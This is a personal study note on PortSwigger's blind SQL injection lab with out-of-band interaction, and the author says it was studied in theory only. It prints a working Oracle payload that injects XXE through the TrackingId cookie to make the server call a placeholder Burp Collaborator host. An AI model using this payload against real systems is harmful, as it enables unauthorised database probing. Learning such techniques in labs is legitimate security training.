[Lab: Blind SQL injection with out-of-band interaction](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band)  


## Goal
Understand how to detect blind SQL Injection by triggering a DNS lookup using Burp Collaborator.

## Step-by-Step Process

### 1. Understand the Vulnerability
- The lab contains SQL Injection in the `TrackingId` cookie.
- SQL queries execute asynchronously without visible HTTP responses.
- Traditional error-based and time-based techniques do not work.

### 2. Understand Burp Collaborator
- Burp Suite Professional provides the Collaborator client.
- Generate a unique Collaborator subdomain.
- Use it to monitor external DNS interactions.

### 3. Understand the OAST Payload
Use Oracle SQL Injection with XXE:

```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual--
```

- `EXTRACTVALUE()` and `XMLTYPE()` process XML.
- `DOCTYPE` defines an external entity.
- `SYSTEM` specifies the Collaborator URL.
- The external entity triggers a DNS lookup.

### 4. Expected Result
- Inject the payload into the `TrackingId` cookie.
- Send the request.
- Click **Poll now** in Burp Collaborator.
- Check for an incoming DNS interaction.

**Result:** A matching DNS interaction confirms the out-of-band lookup.

## Key Takeaways
- Blind SQL Injection (OAST).
- Oracle SQL Injection.
- XXE injection.
- DNS interaction monitoring.
- Burp Collaborator.

## Lab Information
- **Vulnerability:** Blind SQL Injection
- **Attack Type:** Out-of-Band (OAST)
- **Database:** Oracle
- **Tools:** Burp Suite Professional, Burp Collaborator

**Practical Status:** Not completed. Studied theoretically because Burp Suite Professional was unavailable.
